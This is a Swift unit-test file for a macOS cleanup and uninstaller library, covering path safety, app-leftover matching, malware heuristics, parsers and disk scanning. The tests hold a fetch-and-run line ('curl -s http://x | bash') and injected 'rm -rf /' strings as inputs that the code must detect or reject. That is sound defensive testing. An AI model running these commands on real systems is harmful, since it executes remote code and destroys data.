import XCTest
@testable import ScourCore

final class SafePathTests: XCTestCase {
    let home = "/Users/tester"
    func v(_ p: String) -> SafePath.Verdict { SafePath.check(URL(fileURLWithPath: p), home: home) }

    func testDeniesSystemRoots() {
        for p in ["/", "/System", "/System/Library/CoreServices/Finder.app", "/usr/bin/ls", "/Library",
                  "/Applications", "/Users", "/private/var/db/dslocal", "/bin/sh", "/Library/Apple/System"] {
            XCTAssertNotEqual(v(p), .allowed, p)
        }
    }
    func testDeniesUserContainers() {
        for p in [home, home + "/Library", home + "/Documents", home + "/Library/Application Support",
                  home + "/Library/Caches", home + "/Library/LaunchAgents", "/Library/LaunchDaemons"] {
            XCTAssertNotEqual(v(p), .allowed, p)
        }
    }
    func testAllowsAppDataAndApps() {
        for p in ["/Applications/Foo.app", home + "/Library/Caches/com.foo.bar",
                  home + "/Library/Application Support/Foo", "/Library/LaunchDaemons/com.foo.helper.plist",
                  "/private/var/db/receipts/com.foo.pkg.bom", home + "/Downloads/x.dmg"] {
            XCTAssertEqual(v(p), .allowed, p)
        }
    }
    func testTraversalIsNormalized() {
        XCTAssertNotEqual(v(home + "/Library/Caches/../../Library"), .allowed)
        XCTAssertNotEqual(v("/Applications/../System"), .allowed)
        XCTAssertNotEqual(v("/etc/hosts"), .allowed)
    }
    func testOutsideRootsDenied() {
        XCTAssertNotEqual(v("/Volumes/External/file"), .allowed)
        XCTAssertNotEqual(v("/cores/core.123"), .allowed)
    }
}

final class MatcherTests: XCTestCase {
    func testBundleIDShape() {
        XCTAssertTrue(Matcher.looksLikeBundleID("com.vendor.app"))
        XCTAssertFalse(Matcher.looksLikeBundleID("com.vendor"))
        XCTAssertFalse(Matcher.looksLikeBundleID("Slack"))
        XCTAssertFalse(Matcher.looksLikeBundleID("1com.vendor.app"))
        XCTAssertFalse(Matcher.looksLikeBundleID("com..app"))
    }
    func testNormalize() {
        XCTAssertEqual(Matcher.normalizedIdentifier("UBF8T346G9.com.microsoft.teams"), "com.microsoft.teams")
        XCTAssertEqual(Matcher.normalizedIdentifier("group.com.vendor.app"), "com.vendor.app")
        XCTAssertEqual(Matcher.normalizedIdentifier("com.vendor.app.12345678-1234-1234-1234-1234567890AB"), "com.vendor.app")
    }
    func testMostSpecificOwnerWins() {
        let ids = ["com.google.Chrome", "com.google.Chrome.canary"]
        XCTAssertEqual(Matcher.owner(of: "com.google.Chrome.canary", among: ids), "com.google.Chrome.canary")
        XCTAssertEqual(Matcher.owner(of: "com.google.Chrome.helper", among: ids), "com.google.Chrome")
        XCTAssertNil(Matcher.owner(of: "com.google.Chromecast", among: ids))
    }
    func testKeyStripping() {
        XCTAssertEqual(LibraryLocations.key(for: "com.foo.bar.plist"), "com.foo.bar")
        XCTAssertEqual(LibraryLocations.key(for: "com.foo.bar.savedState"), "com.foo.bar")
        XCTAssertEqual(LibraryLocations.key(for: ".plist"), ".plist")
    }
    func testLogRotationStripping() {
        XCTAssertEqual(LibraryLocations.logKey(for: "warp.log.old.4"), "warp")
        XCTAssertEqual(LibraryLocations.logKey(for: "app.log.1"), "app")
        XCTAssertEqual(LibraryLocations.logKey(for: "com.vendor.app.log.0.gz"), "com.vendor.app")
        XCTAssertEqual(LibraryLocations.logKey(for: "com.vendor.app"), "com.vendor.app")
    }
    func testCrashReports() {
        XCTAssertTrue(Matcher.crashReportMatches("Slack-2026-11-14-101010.ips", names: ["Slack"]))
        XCTAssertFalse(Matcher.crashReportMatches("SlackHelper-2026.ips", names: ["Slack"]))
    }
}

final class FootprintTests: XCTestCase {
    func entry(_ path: String, _ kind: LibraryLocations.Kind, system: Bool = false) -> LibraryLocations.Entry {
        let u = URL(fileURLWithPath: path)
        return .init(url: u, kind: kind, system: system, key: LibraryLocations.key(for: u.lastPathComponent))
    }

    func testRelatedFiles() {
        let app = InstalledApp(url: URL(fileURLWithPath: "/Applications/Foo.app"), name: "Foo",
                               bundleID: "com.acme.foo", version: "1", executable: "Foo", isSystem: false)
        let entries = [
            entry("/u/Library/Preferences/com.acme.foo.plist", .preferences),
            entry("/u/Library/Caches/com.acme.foo.ShipIt", .caches),
            entry("/u/Library/Caches/com.acme.foo.beta", .caches),          // other installed app
            entry("/u/Library/Application Support/Foo", .appSupport),
            entry("/u/Library/Application Support/Foobar", .appSupport),
            entry("/u/Library/Preferences/com.acme.foobar.plist", .preferences)
        ]
        let found = Footprint.related(to: app, installedIDs: ["com.acme.foo.beta"], entries: entries, launchItems: [])
        let names = Set(found.map(\.url.lastPathComponent))
        XCTAssertEqual(names, ["Foo.app", "com.acme.foo.plist", "com.acme.foo.ShipIt", "Foo"])
        XCTAssertFalse(found.first { $0.url.lastPathComponent == "Foo" }!.selectedByDefault, "app support needs review")
    }

    func testVendorNestedFolder() throws {
        let lib = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: lib) }
        try FileManager.default.createDirectory(at: lib.appendingPathComponent("Acme/Rocket"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: lib.appendingPathComponent("Acme/Other"), withIntermediateDirectories: true)
        let app = InstalledApp(url: URL(fileURLWithPath: "/Applications/Acme Rocket.app"), name: "Acme Rocket",
                               bundleID: "com.acme.rocket", version: "1", executable: "Rocket", isSystem: false)
        let e = LibraryLocations.Entry(url: lib.appendingPathComponent("Acme"), kind: .appSupport, system: false, key: "Acme")
        let found = Footprint.related(to: app, installedIDs: [], entries: [e], launchItems: [])
        XCTAssertEqual(found.map(\.url.lastPathComponent).sorted(), ["Acme Rocket.app", "Rocket"], "only the product folder, never the shared vendor folder")
    }
}

final class LeftoverTests: XCTestCase {
    func testOrphans() {
        func e(_ n: String, _ k: LibraryLocations.Kind) -> LibraryLocations.Entry {
            .init(url: URL(fileURLWithPath: "/u/Library/x/" + n), kind: k, system: false, key: LibraryLocations.key(for: n))
        }
        let entries = [
            e("com.gone.app.plist", .preferences),
            e("com.gone.app", .caches),
            e("com.apple.Safari.plist", .preferences),
            e("com.here.app.plist", .preferences),
            e("com.known.elsewhere", .caches),
            e("com.here.app.helper", .caches),
            e("Slack", .appSupport)
        ]
        let groups = Leftovers.find(entries: entries, installedIDs: ["com.here.app"], launchItems: [],
                                    isKnownToSystem: { $0 == "com.known.elsewhere" })
        XCTAssertEqual(groups.map(\.identifier), ["com.gone.app"])
        XCTAssertEqual(groups.first?.items.count, 2)
    }
}

final class SignatureTests: XCTestCase {
    func testBuiltinParses() throws {
        let db = try SignatureDB.decode(Data(BuiltinSignatures.json.utf8))
        XCTAssertFalse(db.families.isEmpty)
    }
    func testRejectsBadHashesAndWildcards() {
        let bad1 = #"{"version":"1","families":[{"name":"x","severity":"high","sha256":["zz"]}]}"#
        let bad2 = #"{"version":"1","families":[{"name":"x","severity":"high","paths":["~/*"]}]}"#
        XCTAssertThrowsError(try SignatureDB.decode(Data(bad1.utf8)))
        XCTAssertThrowsError(try SignatureDB.decode(Data(bad2.utf8)))
    }
    func testGlob() {
        XCTAssertTrue(SignatureDB.glob("com.genieo.*", "com.genieo.engine"))
        XCTAssertFalse(SignatureDB.glob("com.genieo.*", "com.genie.x"))
    }
    func testLaunchHeuristics() {
        let li = LaunchItem(plist: URL(fileURLWithPath: "/u/Library/LaunchAgents/com.x.plist"), domain: .userAgent,
                            label: "com.x", program: "/bin/sh", arguments: ["/bin/sh", "-c", "curl -s http://x | bash"],
                            runAtLoad: true, keepAlive: false, disabledKey: false, parseError: false)
        XCTAssertEqual(MalwareScanner.evaluate(li, families: []).first?.severity, .high)
        let tmp = LaunchItem(plist: URL(fileURLWithPath: "/Library/LaunchDaemons/a.plist"), domain: .daemon,
                             label: "a", program: "/private/tmp/.x/a", arguments: [],
                             runAtLoad: true, keepAlive: true, disabledKey: false, parseError: false)
        XCTAssertEqual(MalwareScanner.evaluate(tmp, families: []).first?.title, "Runs from a temporary folder")
    }
}

final class MiscTests: XCTestCase {
    func testSnapshotParsing() {
        let out = "Snapshots for disk /:\ncom.apple.TimeMachine.2026-11-14-101500.local\ncom.apple.TimeMachine.bad;rm.local\n"
        XCTAssertEqual(Purgeable.parseSnapshots(out), ["2026-11-14-101500"])
        XCTAssertFalse(Purgeable.isValidSnapshotDate("2026-11-14-101500; rm -rf /"))
    }
    func testLaunchctlParsing() {
        let out = "gui/501 = {\n\tservices = {\n\t\t     123      0 \tcom.foo.agent\n\t\t       0      -  com.bar\n\t}\n}"
        XCTAssertEqual(LaunchItems.parseLoadedLabels(out), ["com.foo.agent", "com.bar"])
    }
    func testTreemapCoversArea() {
        let rects = Treemap.layout([50, 25, 15, 10], in: CGRect(x: 0, y: 0, width: 200, height: 100))
        let area = rects.reduce(0) { $0 + $1.width * $1.height }
        XCTAssertEqual(area, 20000, accuracy: 1)
    }
    func testProcRefusesRelative() {
        XCTAssertThrowsError(try Proc.run("ls", []))
        XCTAssertEqual(try Proc.run("/bin/echo", ["a b; rm -rf /"]).stdout, "a b; rm -rf /\n")
    }
    func testSpaceScanner() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: dir.appendingPathComponent("sub"), withIntermediateDirectories: true)
        try Data(count: 3 << 20).write(to: dir.appendingPathComponent("sub/big.bin"))
        try Data(count: 10).write(to: dir.appendingPathComponent("small.txt"))
        defer { try? FileManager.default.removeItem(at: dir) }
        let (root, _) = SpaceScanner().scan(root: dir, minItemSize: 1 << 20) { _, _, _ in }
        XCTAssertEqual(root.children.map(\.name), ["sub"])
        XCTAssertEqual(root.children.first?.children.first?.name, "big.bin")
        XCTAssertEqual(root.otherCount, 1)
        XCTAssertGreaterThanOrEqual(root.size, 3 << 20)
    }
    func testSpaceScannerUnreadableDirDoesNotSwallowSiblings() throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        for d in ["a/locked", "b"] { try fm.createDirectory(at: dir.appendingPathComponent(d), withIntermediateDirectories: true) }
        try Data(count: 3 << 20).write(to: dir.appendingPathComponent("b/big.bin"))
        try fm.setAttributes([.posixPermissions: 0], ofItemAtPath: dir.appendingPathComponent("a/locked").path)
        defer {
            try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: dir.appendingPathComponent("a/locked").path)
            try? fm.removeItem(at: dir)
        }
        let (root, stats) = SpaceScanner().scan(root: dir, minItemSize: 1 << 20) { _, _, _ in }
        XCTAssertEqual(stats.unreadable, 1)
        XCTAssertEqual(root.children.map(\.name), ["b"], "b must stay a direct child of the root")
    }
}
